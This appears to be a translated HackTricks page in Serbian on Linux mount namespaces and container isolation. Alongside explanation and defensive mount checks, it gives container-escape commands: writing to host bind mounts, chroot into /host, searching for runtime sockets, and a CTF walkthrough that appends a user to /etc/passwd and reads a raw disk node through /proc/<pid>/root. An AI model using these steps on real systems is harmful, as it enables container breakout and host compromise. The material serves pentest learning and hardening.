# <span class="translation-source-anchor" id="mount-namespace"></span>Простор имена монтирања

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Pregled

Простор имена монтирања контролише **табелу монтирања** коју процес види. Ово је једна од најважнијих функција изолације контејнера јер су корени систем датотека, bind монтирања, tmpfs монтирања, приказ procfs-а, изложеност sysfs-а и многобројна помоћна монтирања специфична за окружење извршавања представљени у тој табели монтирања. Два процеса могу оба да приступе путањама `/`, `/proc`, `/sys` или `/tmp`, али то на шта те путање упућују зависи од простора имена монтирања ком припадају.

Из перспективе безбедности контејнера, простор имена монтирања често чини разлику између „ово је уредно припремљен систем датотека апликације“ и „овај процес може директно да види систем датотека хоста или да утиче на њега“. Зато се bind монтирања, волумени `hostPath`, привилеговане операције монтирања и изложеност `/proc` или `/sys` са дозволом уписа сви врте око овог простора имена.

## <span class="translation-source-anchor" id="operation"></span>Рад

Када окружење извршавања покрене контејнер, обично прави засебан простор имена монтирања, припрема корени систем датотека контејнера, монтира procfs и друге помоћне системе датотека по потреби, а затим, по жељи, додаје bind монтирања, tmpfs монтирања, тајне, мапе конфигурације или путање до хоста. Када се тај процес покрене унутар простора имена, скуп монтирања које види углавном је одвојен од подразумеваног приказа хоста. Хост и даље може да види стварни систем датотека у основи, али контејнер види верзију коју је за њега саставило окружење извршавања.

То је моћно јер контејнеру омогућава да верује како има сопствени корени систем датотека, иако хост и даље управља свим. То је и опасно јер, ако окружење извршавања изложи погрешно монтирање, процес изненада добија увид у ресурсе хоста које остатак безбедносног модела можда није ни био осмишљен да штити.

## <span class="translation-source-anchor" id="lab"></span>Лабораторијска вежба

Приватни простор имена монтирања можете да направите овако:

```bash
sudo unshare --mount --fork bash
mount --make-rprivate /
mkdir -p /tmp/ns-lab
mount -t tmpfs tmpfs /tmp/ns-lab
mount | grep ns-lab
```

Ако отворите другу љуску изван тог простора имена и прегледате табелу монтирања, видећете да tmpfs монтирање постоји само унутар изолованог простора имена монтирања. Ово је корисна вежба јер показује да изолација монтирања није апстрактна теорија; језгро дословно приказује процесу другачију табелу монтирања.
Ако отворите другу љуску изван тог простора имена и прегледате табелу монтирања, tmpfs монтирање ће постојати само унутар изолованог простора имена монтирања.

Унутар контејнера, брзо поређење изгледа овако:

```bash
docker run --rm debian:stable-slim mount | head
docker run --rm -v /:/host debian:stable-slim mount | grep /host
```

Други пример показује колико лако конфигурација окружења извршавања може да направи огромну рупу у граници система датотека.

## <span class="translation-source-anchor" id="runtime-usage"></span>Употреба у окружењима извршавања

Docker, Podman, окружења заснована на containerd-у и CRI-O ослањају се на приватни простор имена монтирања за уобичајене контејнере. Kubernetes користи исти механизам за волумене, пројектоване тајне, мапе конфигурације и монтирања `hostPath`. Окружења Incus/LXC такође се у великој мери ослањају на просторе имена монтирања, нарочито зато што системски контејнери често излажу богатије системе датотека, сличније онима на машинама, него контејнери апликација.

To znači da kada istražujete problem sa kontejnerskim sistemom datoteka, obično ne gledate u neki izolovani Docker problem. Gledate problem prostora imena montiranja i konfiguracije izvršnog okruženja, izražen kroz platformu koja je pokrenula radno opterećenje.

## <span class="translation-source-anchor" id="misconfigurations"></span>Pogrešne konfiguracije

Najočiglednija i najopasnija greška jeste izlaganje korenskog sistema datoteka hosta ili druge osetljive putanje hosta putem bind montiranja, na primer `-v /:/host` ili promenljivog `hostPath` u Kubernetesu. U tom trenutku pitanje više nije „može li kontejner nekako da pobegne?“, već „koliko je korisnog sadržaja hosta već neposredno vidljivo i moguće ga je menjati?“ Promenljivo bind montiranje hosta često svodi ostatak eksploatacije na jednostavno postavljanje datoteka, promenu korenskog direktorijuma pomoću chroota, izmenu konfiguracije ili pronalaženje soketa izvršnog okruženja.

Još jedan čest problem je izlaganje hostovih `/proc` ili `/sys` na načine koji zaobilaze bezbedniji prikaz kontejnera. Ovi sistemi datoteka nisu obična montiranja podataka; oni predstavljaju interfejse za stanje jezgra i procesa. Ako radno opterećenje direktno pristupa verzijama na hostu, mnoge pretpostavke na kojima se zasniva ojačavanje bezbednosti kontejnera više se ne primenjuju ispravno.

Zaštita samo za čitanje je takođe važna. Korenski sistem datoteka samo za čitanje ne čini kontejner automatski bezbednim, ali uklanja veliki deo prostora za pripremu napadača i otežava održavanje postojanosti, smeštanje pomoćnih binarnih datoteka i neovlašćeno menjanje konfiguracije. Nasuprot tome, promenljiv korenski sistem datoteka ili promenljivo bind montiranje hosta daje napadaču prostor da pripremi sledeći korak.

## <span class="translation-source-anchor" id="abuse"></span>Zloupotreba

Kada se prostor imena montiranja zloupotrebi, napadači obično rade jednu od četiri stvari. Oni **čitaju podatke hosta** koji je trebalo da ostanu van kontejnera. Oni **menjaju konfiguraciju hosta** putem promenljivih bind montiranja. Oni **montiraju ili ponovo montiraju dodatne resurse** ako im to dozvoljavaju mogućnosti i seccomp. Ili **pristupaju moćnim soketima i direktorijumima stanja izvršnog okruženja** koji im omogućavaju da od same kontejnerske platforme zatraže veći pristup.

Ako kontejner već može da vidi sistem datoteka hosta, ostatak bezbednosnog modela se odmah menja.

Kada sumnjate na bind montiranje hosta, najpre proverite šta je dostupno i da li se može menjati:

```bash
mount | grep -E ' /host| /mnt| /rootfs|bind'
find /host -maxdepth 2 -ls 2>/dev/null | head -n 50
touch /host/tmp/ht_test 2>/dev/null && echo "host write works"
```

Ako je korenski sistem datoteka hosta montiran uz dozvolu za čitanje i pisanje, direktan pristup hostu često je jednostavan kao:

```bash
ls -la /host
cat /host/etc/passwd | head
chroot /host /bin/bash 2>/dev/null || echo "chroot failed"
```

Ako je cilj privilegovani pristup izvršnom okruženju, a ne direktna promena korenskog direktorijuma pomoću chroota, izlistajte sokete i stanje izvršnog okruženja:

```bash
find /host/run /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
find /host -maxdepth 4 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
```

Ako je prisutan `CAP_SYS_ADMIN`, proverite i da li je moguće kreirati nova montiranja iz kontejnera:

```bash
mkdir -p /tmp/m
mount -t tmpfs tmpfs /tmp/m 2>/dev/null && echo "tmpfs mount works"
mount -o bind /host /tmp/m 2>/dev/null && echo "bind mount works"
```

### <span class="translation-source-anchor" id="full-example-two-shell-mknod-pivot"></span>Potpun primer: prelazak između dve ljuske pomoću `mknod`

Specifičniji način zloupotrebe javlja se kada korisnik root u kontejneru može da kreira blokovske uređaje, host i kontejner na koristan način dele identitet korisnika, a napadač već ima pristup hostu sa niskim privilegijama. U toj situaciji kontejner može da kreira čvor uređaja kao što je `/dev/sda`, a korisnik hosta sa niskim privilegijama kasnije može da ga čita putem `/proc/<pid>/root/` za odgovarajući proces kontejnera.<sup>[[1]](#references)</sup>

Unutar kontejnera:

```bash
cd /
mknod sda b 8 0
chmod 777 sda
echo 'augustus:x:1000:1000:augustus:/home/augustus:/bin/bash' >> /etc/passwd
/bin/sh
```

Sa hosta, kao odgovarajući korisnik sa niskim privilegijama, nakon pronalaženja PID-a ljuske kontejnera:

```bash
ps -auxf | grep /bin/sh
grep -a 'HTB{' /proc/<pid>/root/sda
```

Važna pouka nije tačna CTF pretraga stringa. Poenta je da izloženost kroz prostor imena montiranja pomoću `/proc/<pid>/root/` može korisniku na hostu omogućiti da ponovo upotrebi čvorove uređaja koje je kreirao kontejner, čak i kada je politika uređaja za cgroup sprečavala njihovu direktnu upotrebu unutar samog kontejnera.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Provere

Ove komande služe da prikažu prikaz sistema datoteka u kojem se trenutni proces zaista nalazi. Cilj je uočiti montiranja izvedena sa hosta, osetljive putanje sa dozvolom za upis i sve što deluje šire od korenskog sistema datoteka uobičajenog kontejnera aplikacije.

```bash
mount                               # Simple mount table overview
findmnt                             # Structured mount tree with source and target
cat /proc/self/mountinfo | head -n 40   # Kernel-level mount details
```

Šta je ovde zanimljivo:

- Vezana montiranja sa hosta, naročito `/`, `/proc`, `/sys`, direktorijumi stanja okruženja za izvršavanje ili lokacije soketa, trebalo bi odmah da privuku pažnju.
- Neočekivana montiranja sa dozvolom za čitanje i pisanje obično su važnija od velikog broja pomoćnih montiranja samo za čitanje.
- `mountinfo` je često najbolje mesto da proverite da li je neka putanja zaista izvedena sa hosta ili je zasnovana na slojevima.

Ove provere utvrđuju **koji su resursi vidljivi u ovom prostoru imena**, **koji od njih potiču sa hosta** i **koji od njih imaju dozvolu za upis ili su bezbednosno osetljivi**.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Kad kontejneri lažu: izlazak iz root okruženja i probijanje Docker izolacije](https://www.kayssel.com/post/docker-security-2/)

{{#include ../../../../../banners/hacktricks-training.md}}
